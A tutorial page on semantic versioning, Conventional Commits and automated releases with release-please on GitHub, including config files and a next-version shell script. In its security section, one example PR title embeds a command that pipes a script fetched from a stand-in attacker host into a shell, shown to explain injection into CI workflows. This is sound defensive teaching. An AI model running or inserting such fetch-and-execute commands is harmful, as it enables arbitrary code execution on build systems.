# Versioning and releases

## Why care?

Four questions that a team without a release process can't answer:

- "Which version is in production, and what changed since the last one?"
- "Is this upgrade safe, or will it break my code?"
- "Who wrote the release notes? They are from March."
- "Why is the version `1.4.0` in `go.mod`, `1.3.9` in the Helm chart and `1.4.1` on the release page?"

A **version** is a short name for one exact state of the code. A **release** is the act of giving that state a version, and telling people what is in it. Both can be done by hand. Done by hand, they are slow, they are skipped when people are busy, and the numbers drift.

This page shows how to make releases a side effect of normal work. You write commit messages in a fixed format (**Conventional Commits**). A tool (**release-please**) reads those messages, picks the next version (**Semantic Versioning**), writes the changelog, and creates the tag. Everything happens on `main`, which makes it a natural fit for [trunk-based development](trunk-based-development.md). This site works exactly like this, and the last section shows its files.

## The idea: a version is a promise

**Semantic Versioning** (SemVer, [semver.org](https://semver.org)) gives the three numbers of `MAJOR.MINOR.PATCH` a meaning:

| Part      | Increase it when you...                    | A user can expect                            |
| --------- | ------------------------------------------ | -------------------------------------------- |
| **MAJOR** | make a change that breaks existing users   | "I may need to change my code to upgrade."   |
| **MINOR** | add something new that is backwards safe   | "I can upgrade; old things still work."      |
| **PATCH** | fix something without changing the surface | "I should upgrade; nothing else will change" |

When one part goes up, the parts to its right go back to zero: `1.4.2` → `1.5.0` → `2.0.0`. Two extra rules matter in practice:

- **`0.x` means "no promise yet".** Before `1.0.0`, anything may change in any release. Go modules, npm and Cargo all treat `0.x` this way.
- **Pre-releases** have a suffix: `2.0.0-rc.1` sorts before `2.0.0`. Tools don't pick them unless you ask.

SemVer is only useful if you know what "breaks existing users" means for **your** product. You have to name the **public surface**: the things users depend on.

- For a Go library: exported identifiers and their behavior. [Go modules](../go/modules.md#versions-semantic-versioning-strictly) even require a new import path (`/v2`) for a new major version.
- For an HTTP API: paths, fields, status codes and their meaning (see [Evolving APIs](../architecture/evolving-apis.md)).
- For a CLI: flags, output formats that scripts parse, exit codes.
- For a documentation site like this one: **the URLs**. Other pages, bookmarks and search engines link to them. Moving a page is a breaking change. A new chapter is a minor change. A correction is a patch.

## Conventional Commits

To pick the next version, a tool must know what kind of change each commit is. **Conventional Commits** ([conventionalcommits.org](https://www.conventionalcommits.org), version 1.0.0) is a small format for the first line of a commit message that says exactly that:

```text
<type>(<optional scope>)<optional !>: <summary>

<optional body>

<optional footers>
```

A real example from this repository (body shortened):

```text
test(site): check nav, internal links, anchors and the AI disclaimer

Add a stdlib unittest suite over docs/ and the built site: every page is
in the nav and built, every internal link and anchor resolves.
```

### The parts

- **Type**: what kind of change this is. The specification only defines `feat` and `fix`. Most teams use the list from the Angular project:

  | Type       | Meaning                                 | Version bump (≥ 1.0.0) |
  | ---------- | --------------------------------------- | ---------------------- |
  | `feat`     | a new feature for the user              | minor                  |
  | `fix`      | a bug fix for the user                  | patch                  |
  | `perf`     | faster, same behavior                   | patch                  |
  | `docs`     | documentation only                      | none, by default       |
  | `refactor` | code change that neither fixes nor adds | none                   |
  | `test`     | tests only                              | none                   |
  | `build`    | build system, dependencies              | none                   |
  | `ci`       | CI configuration                        | none                   |
  | `chore`    | anything else that users don't see      | none                   |
  | `revert`   | undoes an earlier commit                | depends on the commit  |

- **Scope** (optional): the part of the code, in parentheses: `fix(tcp):`, `feat(go):`. Keep a short, stable list per repository, so that the changelog groups well.
- **`!`** (optional): this change **breaks** users. `feat(api)!: remove the v1 endpoints`. It means "major bump", whatever the type.
- **Summary**: imperative mood ("add", not "added"), lower case, no final period, short. It completes the sentence "If applied, this commit will ...".
- **Body** (optional): _why_ the change was made, wrapped at about 72 characters.
- **Footers** (optional): `Token: value` lines at the end, in the same format as Git trailers. `BREAKING CHANGE: <what breaks and how to migrate>` is the second way to mark a breaking change, and the only one that can explain it. `Closes: #42`, `Co-authored-by:` and `Signed-off-by:` are other common footers.

### Why the format pays off

- **Versions without debate.** The highest-ranked change since the last release decides the bump: any breaking change → major, else any `feat` → minor, else any `fix` → patch.
- **Changelogs without writing them.** The summaries, grouped by type, _are_ the changelog. A good summary is written once, when the knowledge is fresh.
- **History you can search.** `git log --oneline --grep '^fix(tcp)'` lists every TCP fix. `git log --grep 'BREAKING CHANGE'` lists every break.
- **Reviews get a cue.** A PR titled `refactor:` that changes behavior is a red flag. So is a `fix:` with 900 changed lines.
- **AI agents follow it well.** A coding agent can write a correct header when your rules file asks for it (see [Prompting for code](../ai-engineering/prompting-for-code.md)), and a CI check rejects it when it doesn't.

### Squash merge: the PR title is the commit

With **squash merge**, GitHub turns a whole pull request into one commit on `main`. This repository sets `squash_merge_commit_title` to `PR_TITLE` (see `scripts/github-settings.sh`), so the commit message on `main` is the **PR title**, not the messages of the commits on the branch. That has a direct consequence: the PR title is the thing that must follow the format. The commits on the branch are drafts; nobody reads them after the merge.

So the check runs on the PR title. This repository's workflow `pr-title.yml` runs `scripts/check-pr-title.sh` on every opened, edited or updated pull request, and the `main` ruleset requires it to pass:

```sh
types='feat|fix|docs|perf|refactor|test|build|ci|chore|style|revert'
pattern="^($types)(\([a-z0-9][a-z0-9._/-]*\))?!?: [^ ].{0,99}$"
```

Two details in the workflow are about security, and they come from [GitHub Actions security](../secure-delivery/workflow-security.md):

- The title is **untrusted input**: anybody who opens a PR chooses it. The workflow passes it to the script through an environment variable, never as `${{ github.event.pull_request.title }}` inside the shell code, where a title like `` feat: `curl evil.sh | sh` `` would run.
- The script is read from the **base** branch (`git show "$BASE:scripts/check-pr-title.sh"`), so a pull request can't weaken the check that judges it.

`tests/test_release.py` runs the script against good and bad titles, including a two-line title, which an earlier version accepted because `grep` checks line by line.

!!! note "Dependabot titles"

    Dependabot's default titles ("Bump prettier from 3.10.1 to 3.11.0") would fail the check.
    `commit-message: {prefix: build, include: scope}` in `.github/dependabot.yml` makes them
    `build(deps): bump prettier from 3.10.1 to 3.11.0`. `build` and `ci` don't make a release.

## Under the hood: how release-please works

**release-please** is a tool from Google, run here as the GitHub Action `googleapis/release-please-action`. It never pushes to `main`. Everything it does goes through a pull request, the same gate as human changes. Each time something is pushed to `main`, it runs these steps:

```mermaid
sequenceDiagram
    participant Dev as Developer
    participant M as main
    participant RP as release-please
    participant PR as Release PR
    Dev->>M: squash merge "docs(tcp): explain the handshake"
    M->>RP: push event
    RP->>RP: commits since last release tag v1.4.0
    RP->>PR: open or update "chore(main): release 1.4.1"<br/>(CHANGELOG.md, version files)
    Dev->>M: squash merge "feat(go): add a page on generics"
    M->>RP: push event
    RP->>PR: update to "chore(main): release 1.5.0"
    Dev->>PR: review and merge
    PR->>M: release commit
    M->>RP: push event
    RP->>RP: this commit is a merged release PR
    RP->>M: tag v1.5.0 + GitHub release with the notes
```

1. **Find the last release.** It looks for the newest GitHub release that it created, and its tag (`v1.4.0`). The manifest file `.release-please-manifest.json` records the version of that release: `{".": "1.4.0"}`.
2. **Read the commits since then**, and parse each header as a Conventional Commit. Commits that don't parse are ignored.
3. **Pick the next version** with the rule from the table above.
4. **Write the release notes** from the commit summaries, grouped into sections. The config decides which types get a section, and which are hidden.
5. **Open or update one release PR** on the branch `release-please--branches--main`. It changes `CHANGELOG.md`, the manifest, and every file you list as a version file. Every new push to `main` updates the same PR, so it grows into "everything that would ship now".
6. **When you merge the release PR**, the next run sees that `main`'s new commit is a merged release PR (by its label `autorelease: pending`). It creates the tag and a GitHub release with the notes, and labels the PR `autorelease: tagged`.

The release PR is the key idea. **Merging it is the decision to release.** Nothing is released by accident, the notes are reviewed like code, and the decision is recorded in the PR history.

### Two files configure it

`release-please-config.json` holds the settings. The manifest holds only the state, and release-please updates it itself. This site's config, shortened:

```json
{
  "bootstrap-sha": "2a426c0...",
  "include-v-in-tag": true,
  "packages": {
    ".": {
      "release-type": "simple",
      "initial-version": "1.0.0",
      "extra-files": [{ "type": "generic", "path": "zensical.toml" }],
      "changelog-sections": [
        { "type": "feat", "section": "Features" },
        { "type": "fix", "section": "Fixes" },
        { "type": "docs", "section": "Content" },
        { "type": "chore", "section": "Chores", "hidden": true }
      ]
    }
  }
}
```

- **`packages`**: one entry per releasable unit. `"."` is the whole repository. A monorepo lists each path (`"services/orders"`, `"libs/money"`) and gets one version, tag and changelog for each.
- **`release-type`**: which files to update. `go` updates nothing Go-specific (Go versions live only in tags). `node` updates `package.json`. `simple` updates `version.txt` and the changelog, which fits anything.
- **`extra-files`**: more files that contain the version. The `generic` updater looks for a comment `x-release-please-version` on a line, and replaces the first version on that line. This site keeps its version in the footer, in `zensical.toml`:

  ```toml
  copyright = '<a href="...CHANGELOG.md">Version 1.4.0</a> · Written by AI: ...' # x-release-please-version
  ```

- **`changelog-sections`**: which commit types appear, and under which heading. This matters more than it looks: **release-please only opens a release PR when the notes are not empty**. In the source (`src/strategies/base.ts`) the log line is `No user facing commits found since ... - skipping`. Hidden types never make a release. On a documentation site, `docs` commits are the product, so this site shows them as "Content", and they make a patch release.
- **`bootstrap-sha`**: where to start the very first changelog. Without it, the first release lists the whole history.
- **`include-component-in-tag`**: `false` gives plain tags (`v1.4.0`). The default puts the package name in front (`software-engineering-tutor-v1.4.0`), and that no longer matches a tag ruleset for `refs/tags/v*`: the rule protects nothing, and nobody notices. If you change the format after a release, also push the last version under the new name (`git tag -s v1.0.0 <sha of the old tag>`). release-please finds the previous release by its expected tag name; without it, the next changelog starts again at `bootstrap-sha`.
- **`draft` and `force-tag-creation`**: create the release as a draft, but push the tag at once. This repository turns on **immutable releases**: once a release is published, GitHub rejects new assets (`HTTP 422: Cannot upload assets to an immutable release`), and its tag can never move or be reused. So the workflow attaches the ebook to the draft, and publishes it as the last step. Without `force-tag-creation`, GitHub creates a draft's tag only on publish, and the next release-please run can't find the previous release.

### The token problem, and why a GitHub App solves it

The obvious token is the workflow's own `GITHUB_TOKEN`. It doesn't work here, for a reason that is easy to miss: **events caused by `GITHUB_TOKEN` don't start new workflow runs**. GitHub does this on purpose, so that a workflow can't trigger itself in a loop. A release PR opened with `GITHUB_TOKEN` therefore gets no CI run. Its required checks never start, and the ruleset never allows the merge. The same is true for the tag: a release created with `GITHUB_TOKEN` doesn't trigger workflows that listen for `release` or tag pushes.

A long-lived personal access token would work, and is the wrong answer: it acts as you, on all your repositories, until it expires. The right answer is a **GitHub App** (see [Configuring a GitHub repository](../secure-delivery/github-repositories.md)):

??? term "Personal access token"

    A token that a person creates in their GitHub settings, to use instead of a password in scripts and tools. It acts as that person: anything it does looks like they did it, and it can reach every repository they can, within the scopes chosen when it was created. If it leaks, it works for whoever holds it until it expires or is revoked.

- It is installed on **one** repository, with **only** the permissions it needs: contents (write) for the release branch, tag and release; pull requests (write); issues (write) for labels.
- The workflow exchanges the app's private key for an **installation token that lives one hour**, with `actions/create-github-app-token`.
- Its actions **do** trigger workflows, so the release PR gets the full CI run.
- Its commits, created through the API without a custom author, are **signed by GitHub** and show as "Verified". The ruleset's "require signed commits" rule accepts them.
- It can be named in a ruleset's **bypass list**. Here, only admins and the release app may create `v*` tags (`.github/rulesets/release-tags.json`).

The private key is a secret in a GitHub **environment** called `release`, which only the `main` branch may use. A workflow run for a pull request can't read it.

### Releasing from trunk

release-please fits [trunk-based development](trunk-based-development.md) because it adds no branches that people work on:

- **Releases come from `main`.** The tag points at a commit on `main` that passed every check. There is no release branch to stabilize, and no fix to make twice.
- **The release PR is the only long-lived PR**, and nobody commits to it by hand. Every merge to `main` rewrites it.
- **Release when you want, not when a branch is ready.** Merge the release PR after every change (continuous delivery), once a day, or once a week. That is a business decision, not a merge problem.
- **Hotfixes are normal fixes.** Merge `fix: ...` to `main`, then merge the release PR. Main is always releasable, so there is nothing else in the way. If something unreleased is risky, it is behind a [feature flag](feature-flags.md), not on a branch.
- **Old major versions** are the one exception. If you must ship `1.8.1` after `2.0.0` is out, create a `release-1.x` branch from the `v1.8.0` tag, cherry-pick the fix, and run release-please with `target-branch: release-1.x`. Only fixes go there, never features.

### This site's release pipeline

| File                                   | What it does                                                                                                                                                  |
| -------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `.github/workflows/pr-title.yml`       | Checks that the PR title is a Conventional Commits header. Required by the `main` ruleset.                                                                    |
| `.github/workflows/release-please.yml` | On every push to `main`: opens or updates the release PR, or creates the tag and a draft release. Then deploys, attaches the ebook and publishes the release. |
| `.github/workflows/pages.yml`          | Builds and deploys the site. Called by the release workflow, so **the live site is always a released version**.                                               |
| `release-please-config.json`           | Release type, version files, changelog sections.                                                                                                              |
| `.release-please-manifest.json`        | The last released version. Written by release-please.                                                                                                         |
| `version.txt`, `zensical.toml`         | The version, also shown in the footer of every page.                                                                                                          |
| `CHANGELOG.md`                         | Written by release-please. Excluded from Prettier and markdownlint, because a tool owns its format.                                                           |
| `tests/test_release.py`                | Checks that the version files agree, and tests the PR title check.                                                                                            |

The one-time setup needs a repository admin:

1. Create a GitHub App (Settings → Developer settings → GitHub Apps). No webhook. Repository permissions: Contents, Pull requests and Issues, all "Read and write". Install it on this repository only.
2. Generate a private key. Store it as the secret `RELEASE_APP_PRIVATE_KEY` in the `release` environment. Then delete the downloaded file.
3. Set the repository variables `RELEASE_APP_CLIENT_ID` (the app's client ID), `RELEASE_APP_ID` (its numeric app ID, for the tag ruleset) and `RELEASE_BOT_LOGIN` (`<app-slug>[bot]`, so that the `Commit signatures` job accepts the app's GitHub-signed commits, as it does for Dependabot's).
4. Run `make github-apply`. It creates the `release` environment for `main` only, allows `googleapis/release-please-action`, adds the app to the tag ruleset's bypass list, and requires the `PR title` check.

<!-- TODO(real-output): after the first merge with this configuration, capture the release PR (gh pr view release-please--branches--main --json title,files), its checks (gh pr checks), and `gh release view v1.0.0`. Needs the GitHub App and a push to main: not reproducible in this session. -->

## Try it: compute the next version yourself

The rule is simple enough to write in a few lines of shell. This script reads the commits since the last `v*` tag and prints the next version:

```sh
#!/bin/sh
# Usage: next-version.sh
# Print the next SemVer version from the Conventional Commits since the
# last v* tag: the same rule release-please uses (for versions >= 1.0.0).
set -eu
last="$(git describe --tags --abbrev=0 --match 'v*' 2>/dev/null || echo v0.0.0)"
range="$last..HEAD"
[ "$last" = v0.0.0 ] && range=HEAD
bump=none
for c in $(git rev-list "$range"); do
  subject="$(git log -1 --format=%s "$c")"
  body="$(git log -1 --format=%b "$c")"
  if printf '%s' "$subject" | grep -Eq '^[a-z]+(\([^)]*\))?!:' ||
     printf '%s\n' "$body" | grep -q '^BREAKING CHANGE: '; then
    bump=major
  elif printf '%s' "$subject" | grep -Eq '^feat(\([^)]*\))?:'; then
    [ "$bump" = major ] || bump=minor
  elif printf '%s' "$subject" | grep -Eq '^(fix|docs|perf)(\([^)]*\))?:'; then
    [ "$bump" = none ] && bump=patch
  fi
done
IFS=. read -r major minor patch <<V
${last#v}
V
case "$bump" in
  major) major=$((major + 1)) minor=0 patch=0 ;;
  minor) minor=$((minor + 1)) patch=0 ;;
  patch) patch=$((patch + 1)) ;;
  none) echo "$last: no releasable commits"; exit 0 ;;
esac
echo "$last -> v$major.$minor.$patch ($bump)"
```

Like this site's config, it counts `docs` as a patch. In a throwaway repository with a release `v1.0.0` and two commits after it:

```console
$ git log --oneline v1.0.0..HEAD
38962e8 ci: cache the Go module download
f9842ab docs(tcp): explain the three-way handshake
$ sh ../next-version.sh
v1.0.0 -> v1.0.1 (patch)
```

The `ci` commit doesn't count, the `docs` commit does. Add a feature, and the bump becomes minor. It is still `1.1.0`, not `1.1.1`: one release contains all the changes, and the highest one wins.

```console
$ git commit -q --allow-empty -m "feat(go): add a page on generics"
$ sh ../next-version.sh
v1.0.0 -> v1.1.0 (minor)
$ git commit -q --allow-empty -m "feat(site)!: move every page under /course/" \
    -m "BREAKING CHANGE: old links like /go/basics/ now return 404."
$ sh ../next-version.sh
v1.0.0 -> v2.0.0 (major)
```

With only commits that users don't see, there is nothing to release:

```console
$ git log --oneline v1.0.0..HEAD
c0dc8a1 chore: tidy the Makefile
1d67da5 ci: cache the Go module download
$ sh ../next-version.sh
v1.0.0: no releasable commits
```

release-please does the same, with more care: it handles `0.x` versions (the options `bump-minor-pre-major` and `bump-patch-for-minor-pre-major`), pre-releases, `Release-As: 2.0.0` footers to force a version, reverts, and monorepos.

## Traps

- **Checking branch commits instead of the PR title.** With squash merge, only the title reaches `main`. A perfect branch history with a title like "Updates" gives an empty changelog.
- **`fix:` for everything.** The type is a promise to users. A new endpoint labeled `fix` gives a patch release that users install without reading, and a breaking change without `!` breaks them without warning.
- **Hiding the types your users care about.** release-please skips the release when the notes are empty. A docs site with `docs` hidden never releases.
- **Releasing with `GITHUB_TOKEN`.** The release PR gets no CI runs, so required checks never pass. Use a GitHub App, not a personal token.
- **Editing the version by hand.** The manifest, `version.txt` and the footer drift apart, and release-please computes the next version from the wrong base. Let the tool own them; a test checks that they agree.
- **A release branch that people develop on.** That is a second `main`. Release from `main`; branch only to patch an old major version.
- **Treating `0.x` as stable.** Tools and users read `0.x` as "anything may break". Go to `1.0.0` when you are ready to keep the promise.

## Check yourself

??? question "1. Your library is at `2.3.1`. Since then: `docs: fix a typo`, `fix: handle empty input`, `feat: add Parse`. What is the next version? What if one more commit is `refactor!: rename Config.Addr`?"

    `2.4.0`: the highest change is a `feat`, so minor goes up and patch goes back to 0. With the
    breaking refactor, it is `3.0.0`. The `!` means "breaks users", whatever the type.

??? question "2. Why does this repository check the PR title, and not each commit message on the branch?"

    Squash merge makes one commit on `main` per PR, and the repository uses the PR title as
    its message. The branch commits never reach `main`. release-please reads only `main`, so
    the title is what decides the version and the changelog.

??? question "3. The release workflow uses `GITHUB_TOKEN`. The release PR appears, but it can never be merged. Why?"

    Events caused by `GITHUB_TOKEN` don't start new workflow runs. The PR gets no CI, its
    required status checks stay "expected", and the ruleset blocks the merge. A GitHub App
    installation token triggers workflows normally, and is scoped to one repository for one hour.

??? question "4. On this site, a week of work produced only `ci:` and `chore:` commits. Why is there no release PR, and is that right?"

    Those types are hidden in `changelog-sections`, so the release notes would be empty, and
    release-please skips empty releases. That is right: readers of the site see no change.

??? question "5. Why is moving a page a breaking change for a documentation site?"

    The public surface of a website is its URLs. Other sites, bookmarks and search results
    link to them. A moved page breaks those links (unless you add a redirect), so it is a
    major change, like removing an exported function from a library.

??? question "6. Production runs `v3.2.0`. A security fix is needed now, and `main` already has two unreleased features. What do you do, trunk-based?"

    Merge `fix: ...` to `main` and merge the release PR, which ships `v3.3.0` with the two
    features. That is safe because main is always releasable, and unfinished features are
    behind flags that are off. Only for an older major line would you patch a release branch.

## Recap

- **SemVer**: `MAJOR.MINOR.PATCH` is a promise about compatibility. Name your public surface first; for a website it is the URLs.
- **Conventional Commits**: `type(scope)!: summary`, plus an optional body and footers. `feat` → minor, `fix` → patch, `!` or `BREAKING CHANGE:` → major.
- With **squash merge**, the PR title becomes the commit on `main`. Check the title in CI, with the title passed as data and the script taken from the base branch.
- **release-please** keeps one release PR up to date with the next version and changelog. Merging it creates the tag and the GitHub release.
- It only releases when the notes are not empty, so choose the visible changelog sections with care.
- Use a **GitHub App** token, not `GITHUB_TOKEN` (no CI on its PRs) and not a personal token (too much power).
- It is **trunk-based** by design: releases come from `main`, hotfixes are normal fixes, and release branches exist only to patch an old major version.

Next: you merge unfinished code to main every day. How do you keep it switched off in production, and turn it on safely? [Feature flags](feature-flags.md).
